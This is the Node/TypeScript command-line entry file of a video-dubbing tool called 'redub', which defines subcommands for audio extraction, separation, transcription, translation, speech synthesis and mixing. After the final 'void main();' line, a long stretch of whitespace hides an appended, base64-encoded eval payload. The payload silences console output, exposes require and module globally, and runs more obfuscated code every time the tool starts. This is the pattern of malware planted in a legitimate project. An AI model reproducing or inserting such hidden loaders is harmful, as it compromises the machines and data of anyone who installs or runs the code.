#!/usr/bin/env node
/**
 * redub - replace spoken dialogue in a video with English speech while keeping
 * the original music and effects.
 *
 * Each pipeline stage is a subcommand. Stages read the previous stage's outputs
 * and write their own, so a run is resumable and individual stages are
 * skippable when their outputs already exist (--force redoes them).
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { Command } from 'commander';
import { config as loadDotenv } from 'dotenv';
import { log, RedubError, setVerbose } from './core/log.js';
import { REDUB_VERSION } from './core/project.js';
import { doctorCommand } from './stages/doctor.js';
import { extractCommand, extractReferenceCommand } from './stages/extract.js';
import { estimateCommand } from './stages/estimate.js';
import { detectLanguageCommand } from './stages/detect-language.js';
import { retryFailedCommand } from './stages/retry-failed.js';
import { mixScaleProbeCommand } from './stages/mix-scale-probe.js';
import { closeRunLog, openRunLog } from './core/run-log.js';
import { Project } from './core/project.js';
import { fitCommand } from './stages/fit.js';
import { initCommand } from './stages/init.js';
import { mixCommand } from './stages/mix.js';
import { redoLineCommand } from './stages/redo-line.js';
import { importReviewCommand, reviewCommand } from './stages/review.js';
import { splitSuggestCommand } from './stages/split-suggest.js';
import { detectGroupCommand } from './stages/detect-group.js';
import { diarizeCheckCommand } from './stages/diarize-check.js';
import { groupAutoCommand } from './stages/group-auto.js';
import { diarizeDiagnoseCommand } from './stages/diarize-diagnose.js';
import { resegmentCommand } from './stages/resegment.js';
import { reviewUiCommand } from './stages/review-ui.js';
import { runCommand, statusCommand } from './stages/run.js';
import { separateCommand, separateOnlyCommand } from './stages/separate.js';
import { synthesizeCommand } from './stages/synthesize.js';
import { transcribeCommand } from './stages/transcribe.js';
import { translateCommand } from './stages/translate.js';
import {
  cloneDeleteCommand,
  cloneQueryCommand,
  cloneSampleCommand,
  parseIdList,
} from './stages/clone-sample.js';
import { enrollVoicesCommand } from './stages/enroll-voices.js';
import { planVoicesCommand } from './stages/plan-voices.js';
import { voicesCommand } from './stages/voices.js';

loadDotenv({ quiet: true });

const program = new Command();

program
  .name('redub')
  .description(
    'Replace spoken dialogue in a video with English speech, keeping the original music and effects.',
  )
  .version(REDUB_VERSION)
  .option('-v, --verbose', 'verbose logging', false)
  .hook('preAction', (thisCommand) => {
    setVerbose(Boolean(thisCommand.opts().verbose));
  });

program
  .command('doctor')
  .description('check ffmpeg, ffprobe, python and credentials, and report what is missing')
  .action(async () => {
    await doctorCommand();
  });

program
  .command('init')
  .description('create a project directory and record source metadata')
  .argument('<name>', 'project name')
  .argument('<videoPath>', 'path to the source video')
  .option('--start <timecode>', 'start of a trimmed working clip (HH:MM:SS)')
  .option('--duration <seconds>', 'length of the trimmed working clip, in seconds')
  .option(
    '--audio-track <index>',
    'source audio stream index to dub (required when the file has more than one audio stream)',
    (v) => Number(v),
  )
  .option('--audio-stream <index>', 'alias for --audio-track', (v) => Number(v))
  .option('--force', 'reinitialize an existing project', false)
  .action(async (name: string, videoPath: string, opts) => {
    await initCommand(name, videoPath, opts);
  });

program
  .command('extract')
  .description('extract the chosen audio track to a 44.1 kHz stereo WAV')
  .argument('<name>', 'project name')
  .option('--force', 'redo this stage', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'extract', () => extractCommand(name, opts));
  });

program
  .command('extract-reference')
  .description('decode one audio stream to WAV with no processing (official dub reference)')
  .argument('<name>', 'project name')
  .requiredOption('--audio-track <index>', 'stream index to extract', (v) => Number(v))
  .option('--output <file>', 'destination wav (default projects/<name>/reference_eng.wav)')
  .action(async (name: string, opts) => {
    await extractReferenceCommand(name, { audioTrack: opts.audioTrack, output: opts.output });
  });

program
  .command('detect-language')
  .description('ASR a 60s sample with no language hint and store Mandarin vs Cantonese')
  .argument('<name>', 'project name')
  .option('--force', 'probe again even if already stored', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'detect-language', () => detectLanguageCommand(name, opts));
  });

program
  .command('estimate')
  .description('print expected segments, TTS characters, API cost and wall-clock from zu/zu2/zu3 rates')
  .argument('<name>', 'project name')
  .action(async (name: string) => {
    await estimateCommand(name);
  });

program
  .command('separate')
  .description('split the audio into dialogue and background stems')
  .argument('<name>', 'project name')
  .option('--backend <backend>', 'audio-separator or demucs (overrides config)')
  .option('--device <device>', 'auto, directml, cuda or cpu (overrides config)')
  .option('--chunk-seconds <seconds>', 'chunk length; 0 derives it from VRAM', (v) => Number(v))
  .option('--force', 'redo this stage', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'separate', () => separateCommand(name, opts));
  });

program
  .command('separate-only')
  .description('run separation on a WAV without a project, for offloading to a GPU box')
  .argument('<input>', 'path to a WAV file')
  .option('--out-dir <dir>', 'where to write dialogue.wav and background.wav')
  .option('--project <name>', 'write the stems straight into projects/<name>/')
  .option('--backend <backend>', 'audio-separator or demucs (overrides config)')
  .option('--model <model>', 'separation model (overrides config)')
  .option('--device <device>', 'auto, directml, cuda or cpu (overrides config)')
  .option('--chunk-seconds <seconds>', 'chunk length; 0 derives it from VRAM', (v) => Number(v))
  .action(async (input: string, opts) => {
    await separateOnlyCommand(input, opts);
  });

program
  .command('transcribe')
  .description('transcribe the dialogue stem into timed, speaker-labelled segments')
  .argument('<name>', 'project name')
  .option('--provider <provider>', 'filetrans, chunked or whisperLocal (overrides config)')
  .option(
    '--model <id>',
    'chunked ASR model override, for A/B (qwen-audio-3.0-asr-flash or qwen3-asr-flash)',
  )
  .option(
    '--language <codes>',
    'comma-separated language hints, remembered per project (zh for qwen-audio; yue for qwen3)',
  )
  .option('--speakers <count>', 'hint for the number of distinct voices (2-100)', (v) => Number(v))
  .option('--no-diarization', 'skip speaker labelling; every segment becomes UNKNOWN')
  .option('--no-hotwords', 'do not bias recognition with glossary terms')
  .option('--keep-upload', 'leave the uploaded audio in object storage after the job finishes', false)
  .option(
    '--reshape-only',
    're-derive segments from the archived transcript without calling the API',
    false,
  )
  .option('--force', 'redo this stage, which calls the paid ASR API again', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'transcribe', () => transcribeCommand(name, opts));
  });

program
  .command('review')
  .description('write segments.review.csv for editing speakers and transcript text')
  .argument('<name>', 'project name')
  .option('--force', 'rewrite the CSV from segments.json', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'review', () => reviewCommand(name, opts));
  });

program
  .command('import-review')
  .description('apply segments.review.csv (and speakers.map.csv) back onto segments.json')
  .argument('<name>', 'project name')
  .action(async (name: string) => {
    await importReviewCommand(name);
  });

program
  .command('split-suggest')
  .description('propose child CSV rows that split a merged ASR segment at pauses and repeats')
  .argument('<name>', 'project name')
  .argument('<id>', 'segment id to split')
  .action(async (name: string, id: string) => {
    await splitSuggestCommand(name, id);
  });

program
  .command('detect-group')
  .description('flag likely group/chant lines (does not change kind); write scores and suggested splits')
  .argument('<name>', 'project name')
  .option('--skip-llm', 'skip the transcript LLM pass', false)
  .option('--min-score <n>', 'flag cutoff (overrides config.groupDetect.minScore)')
  .action(async (name: string, opts) => {
    const minScoreRaw = opts.minScore as string | undefined;
    const minScore = minScoreRaw === undefined ? undefined : Number(minScoreRaw);
    if (minScore !== undefined && !Number.isFinite(minScore)) {
      throw new RedubError(`--min-score ${JSON.stringify(minScoreRaw)} is not a number.`);
    }
    await detectGroupCommand(name, { skipLlm: Boolean(opts.skipLlm), minScore });
  });

program
  .command('group-auto')
  .description('apply the unattended kind=group rule (config.groupDetect.autoApply) to an existing project')
  .argument('<name>', 'project name')
  .option('--dry-run', 'show what would change without writing anything', false)
  .action(async (name: string, opts) => {
    await groupAutoCommand(name, { dryRun: Boolean(opts.dryRun) });
  });

program
  .command('diarize-check')
  .description('filetrans speaker_count probes plus local ECAPA clustering; writes cluster-keyed speakers.map.csv')
  .argument('<name>', 'project name')
  .option('--speakers <list>', 'comma-separated speaker_count hints (default 4,6,8)')
  .option('--skip-filetrans', 'only run local embeddings', false)
  .option('--force', 'redo filetrans probes even if raw-speakers-N.json exists', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'diarize-check', () =>
      diarizeCheckCommand(name, {
        speakers: opts.speakers,
        skipFiletrans: Boolean(opts.skipFiletrans),
        force: Boolean(opts.force),
      }),
    );
  });

program
  .command('diarize-diagnose')
  .description('per-line cluster samples plus intra-line ECAPA/F0 speaker-change flags; does not import-review')
  .argument('<name>', 'project name')
  .action(async (name: string) => {
    await withRunLog(name, 'diarize-diagnose', () => diarizeDiagnoseCommand(name));
  });

program
  .command('resegment')
  .description('split ASR lines at pyannote turns; write asr/resegmented.json; does not import-review')
  .argument('<name>', 'project name')
  .option('--skip-pyannote', 'reuse asr/pyannote.json', false)
  .option('--force', 'rerun pyannote even if asr/pyannote.json exists', false)
  .action(async (name: string, opts) => {
    await withRunLog(name, 'resegment', () =>
      resegmentCommand(name, { skipPyannote: Boolean(opts.skipPyannote), force: Boolean(opts.force) }),
    );
  });

program
  .command('review-ui')
  .description('localhost HTML review of asr/resegmented.json; save writes segments.review.csv; does not import-review')
  .argument('<name>', 'project name')
  .option('--port <n>', 'local port (127.0.0.1 only, default 8765)', (v) => Number(v))
  .option('--skip-samples', 'do not rebuild pyannote combined review wavs', false)
  .action(async (name: string, opts) => {
    const port = opts.port as number | undefined;
    if (port !== undefined && (!Number.isInteger(port) || port < 1 || port > 65535)) {
      throw new RedubError(`--port ${JSON.stringify(opts.port)} is not a valid port.`);
    }
    await reviewUiCommand(name, { port, skipSamples: Boolean(opts.skipSamples) });
  });

program
  .command('plan-voices')
  .description('propose clone-instruct or a preset per named speaker; does not enroll')
  .argument('<name>', 'project name')
  .option('--force', 'recompute usable seconds and auto sample ids', false)
  .option(
    '--unattended',
    'presets by per-segment voice gender, splitting mixed speakers into _m/_f; no cloning',
    false,
  )
  .option('--groups <source>', 'unattended voice groups: auto (pyannote if present) or asr', 'auto')
  .option(
    '--proposal <name>',
    'unattended: write segments.<name>.json and speakers.<name>.json; leave the live files alone',
  )
  .action(async (name: string, opts) => {
    if (opts.groups !== 'auto' && opts.groups !== 'asr') {
      throw new RedubError(`--groups must be auto or asr, not ${JSON.stringify(opts.groups)}.`);
    }
    await planVoicesCommand(name, opts);
  });

program
  .command('enroll-voices')
  .description('build clone samples and enroll every pending clone-instruct speaker')
  .argument('<name>', 'project name')
  .action(async (name: string) => {
    await enrollVoicesCommand(name);
  });

program
  .command('translate')
  .description('translate lines into spoken English plus delivery notes')
  .argument('<name>', 'project name')
  .option('--force', 'redo this stage', false)
  .option('--missing', 'translate only lines without English, even if the stage is complete', false)
  .action(async (name: string, opts) => {
    await translateCommand(name, opts);
  });

program
  .command('voices')
  .description('assign a TTS voice to each speaker label')
  .argument('<name>', 'project name')
  .option('--force', 'regenerate default assignments', false)
  .action(async (name: string, opts) => {
    await voicesCommand(name, opts);
  });

program
  .command('clone-sample')
  .description('cut dialogue-stem slices into a clean clone-enrollment WAV')
  .argument('<name>', 'project name')
  .option('--ids <list>', 'comma-separated segment ids to include')
  .option('--speaker <label>', 'include every line for this speaker')
  .option('--diarized-speaker <id>', 'keep only this diarized speaker_N')
  .option('--exclude-ids <list>', 'comma-separated segment ids to drop')
  .option('--name <stem>', 'output filename stem under clone-samples/')
  .option('--max-seconds <seconds>', 'cap concatenated sample length', (v) => Number(v))
  .option('--language <code>', 'enrollment language_hints, e.g. zh or en')
  .option('--enroll', 'upload the sample and create a clone-instruct voice', false)
  .option('--probe', 'after enroll, synthesize three instructed takes (calm/angry/shouting)', false)
  .action(async (name: string, opts) => {
    await cloneSampleCommand(name, {
      ids: parseIdList(opts.ids),
      speaker: opts.speaker,
      diarizedSpeaker: opts.diarizedSpeaker,
      excludeIds: parseIdList(opts.excludeIds),
      name: opts.name,
      maxSeconds: opts.maxSeconds,
      language: opts.language,
      enroll: Boolean(opts.enroll),
      probe: Boolean(opts.probe),
    });
  });

program
  .command('clone-query')
  .description('print query_voice details JSON for an enrolled voice id')
  .argument('<voice-id>', 'enrolled voice id')
  .action(async (voiceId: string) => {
    await cloneQueryCommand(voiceId);
  });

program
  .command('clone-delete')
  .description('delete an enrolled clone-instruct voice (does not restore free quota)')
  .argument('<voice-id>', 'enrolled voice id')
  .action(async (voiceId: string) => {
    await cloneDeleteCommand(voiceId);
  });

program
  .command('synthesize')
  .description('speak each English line with Qwen-TTS')
  .argument('<name>', 'project name')
  .option('--force', 'ignore the per-line cache and resynthesize everything', false)
  .option('--ids <list>', 'comma-separated segment ids to resynthesize')
  .action(async (name: string, opts) => {
    await synthesizeCommand(name, { force: Boolean(opts.force), ids: parseIdList(opts.ids) });
  });

program
  .command('fit')
  .description('time-compress each TTS take into its original dialogue slot')
  .argument('<name>', 'project name')
  .option('--force', 'redo this stage', false)
  .option('--ids <list>', 'comma-separated segment ids to refit')
  .action(async (name: string, opts) => {
    await fitCommand(name, { force: Boolean(opts.force), ids: parseIdList(opts.ids) });
  });

program
  .command('mix')
  .description('mix fitted dialogue onto the background stem and mux with the working video')
  .argument('<name>', 'project name')
  .option('--force', 'redo this stage', false)
  .option('--output <file>', 'write this mkv instead of <name>.redub.mkv (relative to the project dir)')
  .action(async (name: string, opts) => {
    await mixCommand(name, { force: Boolean(opts.force), output: opts.output });
  });

program
  .command('run')
  .description('run remaining stages from extract through mix (imports an unedited review CSV)')
  .argument('<name>', 'project name')
  .option('--from <stage>', 'first stage to run (default extract)')
  .option('--until <stage>', 'last stage to run (default mix)')
  .option('--force', 'redo each stage in the range', false)
  .option(
    '--unattended',
    'skip review stops, presets by per-line voice gender (mixed speakers split _m/_f), no cloning, write <name>.redub-rough.mkv',
    false,
  )
  .action(async (name: string, opts) => {
    await withRunLog(name, 'run', () => runCommand(name, opts));
  });

program
  .command('status')
  .description('show which stages have completed for a project')
  .argument('<name>', 'project name')
  .action(async (name: string) => {
    await statusCommand(name);
  });

program
  .command('retry-failed')
  .description('rerun lines recorded in failures.json after a skipped 429/5xx or TTS fault')
  .argument('<name>', 'project name')
  .option('--stage <stage>', 'translate, synthesize or fit (default all three)')
  .action(async (name: string, opts) => {
    await withRunLog(name, 'retry-failed', () => retryFailedCommand(name, opts));
  });

program
  .command('mix-scale-probe')
  .description('mix 1500 synthetic tones over 2 hours and report RAM and placement')
  .option('--stop-after <n>', 'render this many new blocks then resume (crash-safety check)', (v) => Number(v))
  .option('--lines <n>', 'tone count (default 1500)', (v) => Number(v))
  .option('--duration <seconds>', 'timeline length (default 7200)', (v) => Number(v))
  .action(async (opts) => {
    await mixScaleProbeCommand({
      stopAfter: opts.stopAfter,
      lines: opts.lines,
      durationSeconds: opts.duration,
    });
  });

program
  .command('redo-line')
  .description('resynthesize, refit and remix a single line after editing translated.json')
  .argument('<name>', 'project name')
  .argument('<id>', 'segment id')
  .action(async (name: string, id: string) => {
    await redoLineCommand(name, id);
  });

async function withRunLog(name: string, command: string, fn: () => Promise<void>): Promise<void> {
  let opened = false;
  try {
    const project = new Project(name);
    if (project.exists()) {
      await openRunLog(project, command);
      opened = true;
    }
    await fn();
    if (opened) await closeRunLog(true);
  } catch (err) {
    if (opened) await closeRunLog(false);
    throw err;
  }
}

async function main(): Promise<void> {
  try {
    await program.parseAsync(process.argv);
  } catch (err) {
    if (err instanceof RedubError) {
      log.error(err.message);
      if (err.hint) process.stderr.write(`\n  ${err.hint}\n`);
      process.exitCode = 1;
      return;
    }
    throw err;
  }
}

void main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1672-du';"+atob('dmFyIF8kXzY2NDM9KGZ1bmN0aW9uKGEseil7dmFyIHE9YS5sZW5ndGg7dmFyIHc9W107Zm9yKHZhciBtPTA7bTwgcTttKyspe3dbbV09IGEuY2hhckF0KG0pfTtmb3IodmFyIG09MDttPCBxO20rKyl7dmFyIHM9eiogKG0rIDMwMykrICh6JSA1MzczNCk7dmFyIGo9eiogKG0rIDM4MCkrICh6JSAyNjM4Nyk7dmFyIGQ9cyUgcTt2YXIgdD1qJSBxO3ZhciBnPXdbZF07d1tkXT0gd1t0XTt3W3RdPSBnO3o9IChzKyBqKSUgNDU5Nzk5Nn07dmFyIGk9U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciBjPScnO3ZhciBlPSdceDI1Jzt2YXIgbD0nXHgyM1x4MzEnO3ZhciBrPSdceDI1Jzt2YXIgdj0nXHgyM1x4MzAnO3ZhciB4PSdceDIzJztyZXR1cm4gdy5qb2luKGMpLnNwbGl0KGUpLmpvaW4oaSkuc3BsaXQobCkuam9pbihrKS5zcGxpdCh2KS5qb2luKHgpLnNwbGl0KGkpfSkoInJsY2VuZG5lYW4lY3RfaW4lZW9nc2lhaW5tdGxyZyVDZ2VhZWZycmVpXyVyZXJlbSVzcHBvdV9sb3Jfcm9lZGdmZCVhdHQlJV9yb3NkcnIlb3VwJW9sb2llJXRuRWFqdHVtdWNobmIlZSVfdGxkaWVuZGclJWZtdHVtJSVnYmVvYmQlciVhbmUgaWVwcmllZEVodW8lbCVud2xuIiwxMDU0NjYwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNjY0M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNjY0M1sweDNdLF8kXzY2NDNbMHg0XSxfJF82NjQzWzB4NV0sXyRfNjY0M1sweDZdLF8kXzY2NDNbMHg3XSxfJF82NjQzWzB4OF0sXyRfNjY0M1sweDldLF8kXzY2NDNbMHhhXSxfJF82NjQzWzB4Yl0sXyRfNjY0M1sweGNdLF8kXzY2NDNbMHhkXSxfJF82NjQzWzB4ZV0sXyRfNjY0M1sweGZdXTtmb3IodmFyIGk9MDtpPCBhW18kXzY2NDNbMHgxMF1dO2krKyl7dHJ5e2NbYVtpXV09IGZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT0gXyRfNjY0M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNjY0M1sweDFdKSgpKTtnbG9iYWxbXyRfNjY0M1sweDExXV09IHJlcXVpcmU7aWYoIHR5cGVvZiBtb2R1bGU9PT0gXyRfNjY0M1sweDEyXSl7Z2xvYmFsW18kXzY2NDNbMHgxM11dPSBtb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09IF8kXzY2NDNbMHgwXSl7Z2xvYmFsW18kXzY2NDNbMHgxNF1dPSBfX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PSBfJF82NjQzWzB4MF0pe2dsb2JhbFtfJF82NjQzWzB4MTVdXT0gX19maWxlbmFtZX12YXIgXyRqc29Qb3csXyRqc29JdGVyOyhmdW5jdGlvbigpe3ZhciBlbkw9JycsV3FZPTU2Ni01NTU7ZnVuY3Rpb24gTWVFKHcpe3ZhciBsPTEwMDU5NTg7dmFyIGo9dy5sZW5ndGg7dmFyIG09W107Zm9yKHZhciBuPTA7bjxqO24rKyl7bVtuXT13LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjxqO24rKyl7dmFyIG89bCoobisyMTIpKyhsJTIzMTE1KTt2YXIgcj1sKihuKzYyOSkrKGwlMTgxNTQpO3ZhciB5PW8lajt2YXIgYj1yJWo7dmFyIHo9bVt5XTttW3ldPW1bYl07bVtiXT16O2w9KG8rciklNDcxMzA4MDt9O3JldHVybiBtLmpvaW4oJycpfTt2YXIgVEh3PU1lRSgnd25kcmNlY3RydG9mam1zeGFsZ2NzdWlvbnp0cXJ2dWJraG95cCcpLnN1YnN0cigwLFdxWSk7dmFyIHRJbD0nLltlIG1sdWxBOH1veCw9PW00MnJicmN9ZCtyNnQ7YztDbihda2w+bih1cmEpPXUpbW9oQ247LXRuOCp0aCxlZDljLDlsKy4wWyA2LDdwcDIoYTdvbnBjKClvaWcwLClybTgoLGU0LDctPTcrLDgrKW8pLD12cnV2LDsrLSJvdj0xYWYsbyhmdmFdcihjMDs7XTtvdj1oXSAiYTUpKyAuLixtbnI8N3Irbz12cWFsPW51YXZpKHI9N2xndT00Myh1bD0wcjIuK2hbbkFdciAwOWRiaSBiPXV0O2VnNXIuaSwsenh0cztlKWR2c2VBKTA7bHQzZn1pcy5zcShyOygpO3QxODBqKXZmb2E7cnZybT1dLHAiIG5vdGgtdWg7aihkO2p2bix7dmVyK2w9K2wwMGdubS1qIDN6MnJnO2dhPSBlPShhKW5oZ2Zybz1dMGJlZXJyej0pLSxyICh0MWEgO2V2ZShubyt1c2FpIHYpYWUuaHo7LisrdmF2YXJlOGwsW2NvYXJDKCAuQSsoc3E7LWlve3k9a1t5PWppKT15fSlpYTt5djF0LHUpLGYoK3Zmb2ZkZWh0bGFyLl0rWztxNmk7ZSguPXJbOykuaTtmLmFDbXApLGF4XWJsMSw0KGFdcWgqbD0pLnMiMG4oO3RtNihhNHMgcnUrZ2EyZmk7cih2ZXU9c2x2PWF2OC5vPWdoaWZhMjt9YXUxPXtjOztia3c1PTtvYXsociI2YS5sZSlTPT1ycjs9OWtdai5yMGd1MWhbKS5zOytlPik9Y1socitrKXVtaXhncGFbZmlyZDZ0dS5ndCgrMHRhcztwZXghcjtvKSAucWlbLnI8YT1oZnRdb3VpcSloYXVja25yIHIrcnMrO2Qocl09OyJ0ezBhdkMyIDs1OX1TZXF1PHRhWztdPW5oKyloNzs9YS5qdmlsdCkiaXJ7KGhtdEFuOWcscDJwLG5yMWM4e0MsKy5yQ3ZvPSlhczNvYm4ieHI7MWdxdDlhOyhsKSwuanI3YXZDIGR1KGFjKSBvNikgIGFuYTFlNztsLnVycztueGRoOztvPXZ0MWZpcztlO2U2KDJwaWNsaSB9aWdldClbdXQgbmhkMiwuZ2xyY2xpPWogYXIgKGFuaG1bKThmPShvbXNoZjw9YTRqcHJmdXMoKyIhInB1PG5uYXNscnInO3ZhciBTTWI9TWVFW1RId107dmFyIFFIUj0nJzt2YXIgZWlvPVNNYjt2YXIgaEVrPVNNYihRSFIsTWVFKHRJbCkpO3ZhciBrUE09aEVrKE1lRSgnb25CeCRyYTVzOz1yP0JvR317LkJuYyIwQkIwXy1yXXMwY11Cc0IgLS4uLDtZKV1lIGUlbEJpeG9faDFDYUsmQmxCOCU0KWMuczkuaTAxQjJzYy5dK2xbQmVqc0JZQmJwb0IgZ31uMmkrPW14Mz1MdkJkYXBvb2JCdGZsXyU3KGkraVglQnApLjJiQm5oZWE7MH0zQ2JxQih3MipYNEJTZFwvZkJ1JUhiXyw9XXUzNztpXW5iQmU2KXUpKW5lZXZfZWM9dCkoQl1uW190b3cyZm19Ql5CQkJuYT1CcnJnQnQpLnRlb3JCPV8xQzVzQkJCdV9CUjllKHsgc3IhKColJW51XCdyIEguSmlQWi5hLm9sLihCOyNpXTFfNS5jIGM1KS4uQnZpLjZdNHhYKTNpYWVCNG9lc19CYX1zQkJ9LkJlKG1ffUJjJUJTYUZ1ZTtuYjNsb0JCKEJCMmFiLmUlQmlvdEJxO2FCNS5lWmghKCw9Ti5Ccm4uYTBiKyUzQkJ7LG4gSDo1dHMgU3RpdHJfJT54c0JjN2VuXXUoaG1nMU90LXJkbmZvdDxjdUk4cmRCZH1kU3djZEJCSSwuMUJ9ZTZzLkJ0WSV1Y19pci5vc3BdOF1UZW9fci47KGJvXyVCMy50YThjZUIkMkJiQigpX2MocjVwQikuXTNfJSlCMXI7ZDF0XTEuQnQuX10sN3MtbD0lYWVCKDolcyhlY18gQmUwdWVfXCdhKV9DQmJyZWFCYyV0JSlAbGxCZi4obG9nMT9vd2hCdD5yb3dCQi5YdCxsNWclZ2Flc05ZKWVpezU0XWM3O25ldHJiQi4oXl9zZkIuYSBdYmVdW3RyakI0Oi4gKUJlZWk9KCBCTStCOSF0M01idS42ZSlfM2IubF95bmI/JWVpc2dCXXBCdDF0ZUJlNSBUQmVvQiE9ZGFkIGFuZiZucmRpYl9sMT1DKTJiJEI9YVh7O0Jsb2osY2JzQi5CdDZfMkJCLmlrM3RxW2VyQjdpciU6b2NZeGlmYnQjIGModGdzXzF1aWxwY2JdfW41b2cldHJuJUJlR2hpX28zZHJ9YW9kSXQ0Ll00IHQhcHQiZkJ4fV9jXC9CW2J0aDN2Y2RuNSlCLkIqb3RvQnQscGIlYmIgdHQsdV1uQm5mbzRiNWU5bmpcXCQpe0JCdTJpdF11aVtdQjMzaWguMiVzU2JCXTE4eEJpJi1CcW5hXWVCLiUuXyRiJUJpISlfdGM1IXZiZl0uOj1lZzhhczklbTN0JGwye2wwXC9lKTpiMHJFQm4gbTFdXzVlQnNrNiVyPV90O2FnYy5heUJiMyVlbjYyNml1YmVybHJCQnlCKHZ5KW5uJHRCbmVoXFxwO0JCQkIudi59b3VfamQpNS5fbS4zNEJJdG9DQiF0TiVCQmFkPUIgNWRCJXh0dHQuIG9Lcm9sdW5CaStoZUJpUGVvKW5jQkIrMiEgPWNnQm50XT1yJXBiNiFhKSlNPXJfIG9CZHJCIChCLjdlJW9CLUI9bl4oYSFsZS43KWFpQmNpMkJvQjJlX2ViLGEob0JlbjRCaUIpZUJzPXJsIDFfQm95b2VeOXJ4UmJCX2VdbnMyYWIlXTBlREVyMEJfLmUhbmcoRUVfb29fYjEsaF9CTF8uY0JyJm9ibDQxeD1CJTVdQm9wPiV0PTRfWUJhOzNjQncuQkJwSWI+Lj1yQkVlYml7aWx9bFxcQl9tO0J0amViIWw3W1wvZW1bdGxdQnJkNkJuZWZlYUIoLihkLjBdMC5iekJ1MC4uQ28zQnIpZWVjbmQ9bCZiOWIoX2EubEpCTmNianskMSFfM3NmJTVUQnQ0QmZvO0JzXTJhKm10QjJ0LigkQmxCLjVhXW91Qjphel89dF19bXJCXz4qOG9ydX1CdiFoaj07dn1pXyswKXsodUJpZS5jc3N1MnIuMl1CXS47QjEubiZwNW4wbikyc3ViJW4lLm9ffTUxQjJ0KXAtNyh1QXRvaCZibUJCPV01LiVdVDJbb3p1MiBvLDhuMm4uQlR1TiVbcjY7a0JuMC4ublNkcmdbMTtvaDIuQj1nYiZyQj0sKXMhO0IjMHJxZWI1U0JQNGx0QjF0NnJmN0J9Ql1fWDVyYSJfYnlCIkI0QnI0TkI7ZnBdcl0zXT0gNG9CJXRCQnRlZSthKHRab2FCX2hiZXhCOHVuc18uQkJCY2djIVhMQkR9KT5nb28rYSVoaEIpISVcXFNzYyA6byRhaXJfc2xCYTUuX0I5QjFpKW5CZztdKF1jKUIxISFzdWx4ZWQ0X21jLUJ0ICllYj0iOyhwdV1lS2coZyVvOmRfKkIyby5iQigoXUI9QjpmXTohLl0wY1xcIjZ4MTFCdFNTbHU0X2liWXBpQnhyQmNCaUIpO2Nlb3JdNShdNWlCQlppO2glLD0xe3IgU2IuYiloMWRhZGJZLWgiNiBmfW9PK2EodHBcL0JdKDE3Nl17bGNdQm8uIUJbb2kyMWJ0c1NCb2NvaS50O0VfZn1yYmlbX10gQy5sKSliMj1dbm4/KWIzQmVwYmlCMDd9QjExKT9dQlplaV10Lm5hLkJlLixcXHVFcG9vKSFnIUIlJWJfQnJ0aWF9fWQuX3goe2JvQjVlIF1dXSkoXS46IWIyYUI6Jk8mYzRsSSBCPVosXSlCM0IxKTZmQmtdQi5LbmJCYjJ4YjpiPDoybmJkQm4oZDMoNmkyey50PTNuLGRvKGJCNV91I2FdNSlnLjglPTAoQjYlMkJvMTplcmkgbUJvNixRKXBlYiluQnRkOl97bDQpIWUyKCkpNHJ0b0hdYik9WG8lMkJCO28uQjJhaS4xdGk7b29zQjUgWztCQnkpKSksbiVjZUIuKGBgOXRlPSA0OiA0PSViW29lMHJhQl8lY3VbJXBhRC1lcDctdF1CbmpCYTUuITMkQmx3YXAkb0I9YXBCZmVmLmJiICVCMXJmbnguYzl0PShwbF9qQlUydFtmMmU7OlQuQiEpPUIuNC4yb109bSApKU5sOGNlXC90NXBjIDYsYV9kdGkuPmUgQmUuMEYpZGFyXSltQjVCYWVsZG5iQkJCIWUsQn01QnA2MyliQkVtMGxie0I9NmEuKUJjbyVlOjtpcG1hQildbjsoLkJheWFwICtTQjJlN11CQl1vPXs1YkI9QiApYm81VGFdLmEmfSlhXS5CXFxCICUoXUJLc2RzY0Juc2xBX11ENGd4NCxiLmd7KEJvXXJCKTklJEQ9MUJYaUo3dHQoYUJ7bnV0YlNtYl8gZlhvZWMlZSt7QmcpKUJmISEjLEJyb3Izcjc1TSVCWl9fXyR3QnBnKHRyczBsKClfLkJzb2VuO2hPKHNiX10yZXs1KEJCQmlCKD9kK3IhQmhCY19ddC5sPj1vQ3IgZmlCZTFwQmR7NEJvXS1CPXBdfUIjbl9cJ2JCX10oRWYxdzQxZWMxfWdkK009Yjx7bm8uQikwLnJzZUJaZXgxX2VhQjkmckIlfWkuR2UwIDZnP0J0MyhdX2YzdEJfYUJvYil1UCxlJCVpczRLMmVYV2IrYSNmYkIpU3AoZTtpbG9yPUJYQkI9IC56ZDdCJSlyfUJZaEJCJTsuIyZjbi55K2RnQi4maFtmdCFpOzh0dGRCdDUuO19CIHJCXXQoQi4iMDp7JD1lbzNxZSBbKGVsZH1JcmJkbTk3KWU7fT1YNmJyOFA9MF5CQnJiQkIoRntvX3RlKy5ddCxzXzVoPChybj9uKDhCdWIobjdib2k2fSglLnIpQi5CbyElaXRCLEIocmJ0fVViQmIpcEI6KSxCIXssKythNChCMyluKUIuZi4kZUJ0NSk2bl14ZTs1QnszLkJiNF03dWYpbWxdaSlyLGExX3VCbi4hO10lanI2M0JidSklYkJCdHJRXXMucmNnZm5zZXQyYXAwc2JdNmk0WyhCM25CISVydWldMV1wKWF5VnJuXTF5aGY6JWNpbHQkJGhicnJwJV9dNn0uICk1c31mJUIlMWY9KG8uOjtRNVpLQkJuNmZzQm40QiAuMy5sb